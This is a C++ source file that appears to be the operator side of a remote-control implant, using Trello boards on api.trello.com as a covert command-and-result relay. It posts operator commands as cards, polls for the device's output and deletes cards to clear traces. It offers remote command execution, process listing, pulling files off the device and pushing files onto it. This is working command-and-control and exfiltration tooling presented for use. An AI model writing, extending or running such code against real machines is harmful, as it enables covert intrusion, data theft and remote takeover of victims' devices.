#include "session.h"
#include "../config.h"
#include "../common/http_utils.h"
#include "../common/trello_api.h"
#include "../common/file_transfer.h"

#include <windows.h>
#include <iostream>
#include <thread>
#include <chrono>
#include <cstring>

static std::string WaitForResult(const std::string& resListId, int timeoutSecs = 30) {
    auto start = std::chrono::steady_clock::now();
    while (true) {
        std::string cmd, out;
        if (FetchSingleResult(resListId, cmd, out)) {
            return out;
        }
        auto now = std::chrono::steady_clock::now();
        if (std::chrono::duration_cast<std::chrono::seconds>(now - start).count() > timeoutSecs)
            return "";
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }
}

static std::string FileBaseNameLocal(const std::string& path) {
    size_t pos = path.find_last_of("/\\");
    if (pos == std::string::npos) return path;
    return path.substr(pos + 1);
}

static void HandleDownloadCommand(const std::string& cmd,
                                  const std::string& cmdListId,
                                  const std::string& resListId,
                                  int pollIntervalSecs) {
    std::string cmdCardId = PostBoardCommand(cmdListId, cmd);

    std::string manifestDesc;
    std::string resultCardId;
    bool transferFailed = false;
    auto deadline = std::chrono::steady_clock::now() +
                    std::chrono::seconds(pollIntervalSecs * 5 + 20);

    while (std::chrono::steady_clock::now() < deadline) {
        std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
        std::string cardsJson = HttpGet(L"api.trello.com", BuildPath(listPath).c_str());
        auto names = JsonExtractArrayStrings(cardsJson, "name");
        auto descs = JsonExtractArrayStrings(cardsJson, "desc");
        auto cardIds = JsonExtractArrayStrings(cardsJson, "id");
        size_t count = names.size();
        if (descs.size() < count) count = descs.size();
        if (cardIds.size() < count) count = cardIds.size();

        for (size_t i = 0; i < count; ++i) {
            if (!TransferResultNameMatches(names[i], cmd)) continue;

            std::string desc = UnescapeJson(descs[i]);
            if (desc.rfind("TRELLO_FILE_MANIFEST:", 0) == 0) {
                manifestDesc = desc;
                resultCardId = cardIds[i];
                break;
            }
            if (!desc.empty()) {
                std::cout << "[-] Download failed: " << desc << "\n";
                HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cardIds[i]).c_str());
                transferFailed = true;
                break;
            }
        }
        if (transferFailed) break;
        if (!manifestDesc.empty()) break;
        std::this_thread::sleep_for(std::chrono::seconds(1));
    }

    if (!transferFailed) {
        if (manifestDesc.empty()) {
            std::cout << "[-] Download timed out.\n";
            HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cmdCardId).c_str());
        } else {
            std::cout << "\n[+] Device file sync complete.\n";
            std::cout << "Card ID: " << resultCardId << "\n";
            std::cout << "Manifest: " << manifestDesc << "\n";

            std::string originalName = JsonExtractString(
                manifestDesc.substr(std::strlen("TRELLO_FILE_MANIFEST:")),
                "originalName");
            if (originalName.empty())
                originalName = "downloaded_file.bin";

            CreateDirectoryA("downloads", NULL);
            std::string localPath = std::string("downloads\\") + originalName;
            std::cout << "[*] Saving to " << localPath << "...\n";

            std::string dlError;
            if (DownloadCardFile(resultCardId, localPath, dlError)) {
                std::cout << "[+] Saved: " << localPath << "\n\n";
            } else {
                std::cout << "[-] Local save failed: " << dlError << "\n\n";
            }
        }
    }

    if (!resultCardId.empty()) {
        HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + resultCardId).c_str());
    }
}

static void HandleUploadCommand(const std::string& cmd,
                                const std::string& cmdListId,
                                const std::string& resListId,
                                int pollIntervalSecs) {
    std::string localPath = cmd.substr(7);
    size_t first = localPath.find_first_not_of(" \t\r\n\"'");
    size_t last = localPath.find_last_not_of(" \t\r\n\"'");
    if (first == std::string::npos) {
        std::cout << "[-] Usage: upload <local-filepath>\n";
        return;
    }
    localPath = localPath.substr(first, last - first + 1);

    std::string stagingName = "upload-staging " + FileBaseNameLocal(localPath);
    std::string stagingCardId = CreateTrelloCard(resListId, stagingName);
    if (stagingCardId.empty()) {
        std::cout << "[-] Failed to create staging card.\n";
        return;
    }

    std::cout << "[*] Uploading local file to Trello...\n";
    std::string attachUrl;
    std::string upError;
    if (!UploadFileToTrello(localPath, stagingCardId, attachUrl, upError)) {
        std::cout << "[-] Staging upload failed: " << upError << "\n";
        HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + stagingCardId).c_str());
        return;
    }

    std::string syncCmd = "upload " + stagingCardId;
    PostBoardCommand(cmdListId, syncCmd);
    std::cout << "[*] Waiting for device to pull file...\n";

    std::string result = WaitForResult(resListId, pollIntervalSecs * 10 + 60);
    if (result.empty()) {
        std::cout << "[-] Upload to device timed out.\n";
    } else {
        std::cout << result;
        if (!result.empty() && result.back() != '\n')
            std::cout << "\n";
    }

    HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + stagingCardId).c_str());
}

void RunInteractiveSession(const std::string& deviceKey,
                           const std::string& cmdListId,
                           const std::string& resListId,
                           int pollIntervalSecs)
{
    PostBoardCommand(cmdListId, "!session_start");
    std::string sessionResp = WaitForResult(resListId, pollIntervalSecs * 2 + 10);
    if (sessionResp.empty() ||
        (sessionResp.find("Session started") == std::string::npos &&
         sessionResp.find("already active") == std::string::npos))
    {
        std::cout << "[-] Failed to start session. Response: " << sessionResp << std::endl;
        return;
    } else if (sessionResp.find("already active") != std::string::npos) {
        std::cout << "[+] Session was already active.\n";
    } else {
        std::cout << "[+] " << sessionResp << std::endl;
    }

    FetchAllResults(resListId);

    std::cout << "Type commands below. Use 'exit' to quit.\n";
    std::cout << "Use 'download <path>' to pull a file from the device (saved under downloads\\).\n";
    std::cout << "Use 'upload <local-path>' to push a local file to the device working directory.\n";
    std::cout << "Use 'set_poll <seconds>' to set the poll interval for the device.\n";
    std::cout << "Use 'dir' to list the contents of the current working directory.\n";
    std::cout << "Use 'cd <path>' to change the current working directory.\n";
    std::cout << "Use 'tasklist' to list the running processes on the device.\n";
    std::cout << "Use 'copy <source> <destination>' to copy a file from the device to the local machine.\n";
    std::cout << "Use 'execute <command>' to execute a command on the device.\n";

    while (true) {
        std::cout << deviceKey << " > ";
        std::string cmd;
        std::getline(std::cin, cmd);

        if (cmd.empty())
            continue;

        if (cmd.rfind("set_poll ", 0) == 0) {
            try {
                int secs = std::stoi(cmd.substr(10));
                if (secs >= 1) {
                    pollIntervalSecs = secs;
                    PostBoardCommand(cmdListId, "!set_poll " + std::to_string(secs));
                    std::this_thread::sleep_for(std::chrono::seconds(pollIntervalSecs * 2));
                    FetchAllResults(resListId);
                }
            } catch (...) {
            }
            continue;
        }

        if (cmd == "exit" || cmd == "quit") {
            PostBoardCommand(cmdListId, "!session_stop");
            std::this_thread::sleep_for(std::chrono::seconds(pollIntervalSecs * 2));
            FetchAllResults(resListId);
            break;
        }

        if (cmd.rfind("download ", 0) == 0) {
            HandleDownloadCommand(cmd, cmdListId, resListId, pollIntervalSecs);
            continue;
        }

        if (cmd.rfind("upload ", 0) == 0) {
            HandleUploadCommand(cmd, cmdListId, resListId, pollIntervalSecs);
            continue;
        }

        PostBoardCommand(cmdListId, cmd);

        const int maxTries = 5;
        bool gotOutput = false;
        for (int i = 0; i < maxTries; ++i) {
            std::this_thread::sleep_for(std::chrono::seconds(pollIntervalSecs));
            std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
            std::wstring wListPath = BuildPath(listPath);
            std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
            if (!cardsJson.empty()) {
                auto cardIds = JsonExtractArrayStrings(cardsJson, "id");
                if (!cardIds.empty()) {
                    if (FetchAllResults(resListId)) {
                        gotOutput = true;
                        break;
                    }
                }
            }
        }

        if (!gotOutput) {
            std::cout << "[!] No response after " << maxTries * pollIntervalSecs << " seconds." << std::endl;
        }
    }
}
